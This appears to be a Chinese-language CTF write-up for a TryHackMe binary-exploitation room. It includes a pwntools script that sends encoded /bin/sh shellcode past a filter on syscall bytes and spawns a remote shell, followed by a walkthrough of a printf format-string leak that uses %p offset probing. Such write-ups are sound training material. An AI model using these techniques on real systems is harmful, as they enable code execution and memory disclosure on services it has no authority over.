---
date: 2025-02-18T15:54:23+08:00
title : 'TryHackMe-TryPwnMe Two'
categories:
  - Target Machine
tags:
  - tryhackme
---

```text
$ md5sum materials-trypwnmetwo-1736914672618.zip
d69d965f7c372efb35c891ee094cbdce  materials-trypwnmetwo-1736914672618.zip

TryExecMe 2:
main:
```

![截图 1](assets/001.png)

```text
forbidden:
```

![截图 2](assets/002.png)

![截图 3](assets/003.png)

```text
Edit->Plugins->Hex-Rays Decompiler->Options-> Default radix
```

![截图 4](assets/004.png)

```text
$ cat exploit.py
#!/usr/bin/env python3

from pwn import *

context.update(os="linux", arch="amd64", log_level="error")

r = remote("10.10.155.215", 5002)

# Generate shellcode to spawn a shell
shellcode = asm(shellcraft.sh())

# Encode the shellcode to avoid 0x0f and 0xcd
encoded_shellcode = encode(shellcode, avoid=b"\x0f\xcd")

r.recvuntil(b"Give me your spell, and I will execute it: \n")
r.sendline(encoded_shellcode)
r.interactive("$ ")


$ python3 exploit.py

Executing Spell...

$ id
uid=1000 gid=1000 groups=1000
$ ls
flag.txt
run
$ cat flag.txt
THM{TryExecMe-reveng3-with-no-s1sc4lls-nic3}
```

用 shellcraft.sh() 生成一个 Linux 下的汇编指令片段（功能是调用 /bin/sh 打开一个 shell）。

asm() 将此汇编代码转换成机器码（二进制指令），称为 shellcode。

某些程序会过滤特定字节（如 0x0f 和 0xcd，可能与系统调用或指令限制有关）。

encode() 对 shellcode 进行编码或变形操作，绕过这些限制（如用异或运算修改字节）。

将处理后的 shellcode 发送到目标服务器的指定端口（这里是 5002）。

如果目标程序存在漏洞（比如将输入数据当作代码执行），服务器会执行这段 shellcode，攻击者即可通过

r.interactive() 获取交互式 shell。

```text
Not Specified 2:
```

![截图 5](assets/005.png)

漏洞原理

未使用固定格式字符串：

printf 函数的第一个参数应为格式字符串（如 printf("%s", buf)），但此处直接将用户控制的 buf 作为格式字符串。

若用户输入包含格式化符（如 %x、%p、%n 等），printf 会按这些符号解析内存。

危险操作：

内存泄露：通过 %x、%p 等符号可以读取栈上的数据（如函数返回地址、canary 值）。

任意地址写：通过 %n 格式符可向指定地址写入数据（如修改返回地址、函数指针）。

```text
$ nc 10.10.155.215 5000
  _______ _    _ __  __
 |__   __| |  | |  \/  |
    | |  | |__| | \  / |
    | |  |  __  | |\/| |
    | |  | |  | | |  | |
    |_|  |_|  |_|_|  |_|


Please provide your username:
%p
Thanks 0x7fff8850e8f0
```

为什么是第6项？ [测试原理]：

在 64位系统 中，函数调用约定规定：前 6 个参数依次通过寄存器 RDI, RSI, RDX, RCX, R8, R9 传递，第 7 个及之后的参数才会从栈中获取。

但对于 格式化字符串漏洞，存在以下特殊行为：

当执行 printf(buf) 时：

第一个参数 buf（格式字符串）通过寄存器 RDI 传递。

但 printf 解析格式字符串时：

遇到第一个 %p，会尝试从 RSI 寄存器读取参数。

遇到第二个 %p，从 RDX 寄存器读取。

依此类推，直到第 6 个 %p 从 R9 寄存器读取。

第7个及之后的 %p 才会从栈中读取数据。

测试输入的构造：

```text
AAAAAAAA%p.%p.%p.%p.%p.%p"
```

此处 AAAAAAAA 是输入内容，后续 6 个 %p 会依次读取寄存器 RSI、RDX、RCX、R8、R9，然后是栈上的第一个参数。

关键点：你的输入字符串 AAAAAAAA 保存在栈上（作为 buf 的内容），当执行 printf(buf) 时：

格式字符串（即 buf）起始地址会位于栈中某个位置。

前 5 个 %p 显示的是寄存器中的值（可能是环境残留值）。

第6个 %p（最后一个）才会读取栈上第一个用户输入的数据（即你的 AAAAAAAA）。

为什么栈上显示到第6位？

你的输入 buf 存储在栈中，格式字符串 %p.%p.%p.%p.%p.%p 会被逐级解析：

前5个 %p 对应寄存器 RSI、RDX、RCX、R8、R9，但如果没有值传递，可能会显示 (nil) 或随机值。

第6个 %p 从栈中读取的值，此时栈指针已经指向 buf 的起始地址，因此显示的是 AAAAAAAA（即 0x4141414141414141）。

如何测试出偏移量？

通过 逐步增加 %p 的数量并观察输出：

输入 %p.%p.%p.%p.%p.%p：

```text
0x7f31fa505723.(nil).0x7f31fa426297.0x9.0x4.0x4141414141414141
```

观察到最后一个 %p 显示 0x4141...，说明此处读取到了 AAAAAAAA。

规律总结：

如果输入 AAAAAABBBBCCCC%p.%p.%p.%p.%p.%p，最后一个 %p 是 AAAAAABB，则说明目标数据出现在第 N 个 %p。

通过此方法可精确找出用户输入在栈中的偏移量。

偏移量的作用：漏洞利用

定位原理：

64位系统下，前6个参数由寄存器传递，之后的参数栈传递。

利用 %p 逐步读取寄存器，直到读取到栈中的用户输入。

你的案例中，第6个 %p 访问到用户输入，说明 buf 在栈中的位置对齐后对应第6个参数。

核心作用：

确定用户输入在栈中的参数位置（偏移量）。

利用此偏移量构造攻击载荷（如泄露敏感数据、覆盖内存）。

掌握偏移量的位置后，你可以尝试构造利用脚本实现提权或控制程序执行流。

```text
$ nc 10.10.155.215 5000
  _______ _    _ __  __
 |__   __| |  | |  \/  |
    | |  | |__| | \  / |
    | |  |  __  | |\/| |
    | |  | |  | | |  | |
    |_|  |_|  |_|_|  |_|


Please provide your username:
AAAAAAAA%p.%p.%p.%p.%p.%p
Thanks AAAAAAAA0x7fff7b511300.(nil).0x7a5c7467aa37.0x7.0x7a5c74796040.0x4141414141414141
```
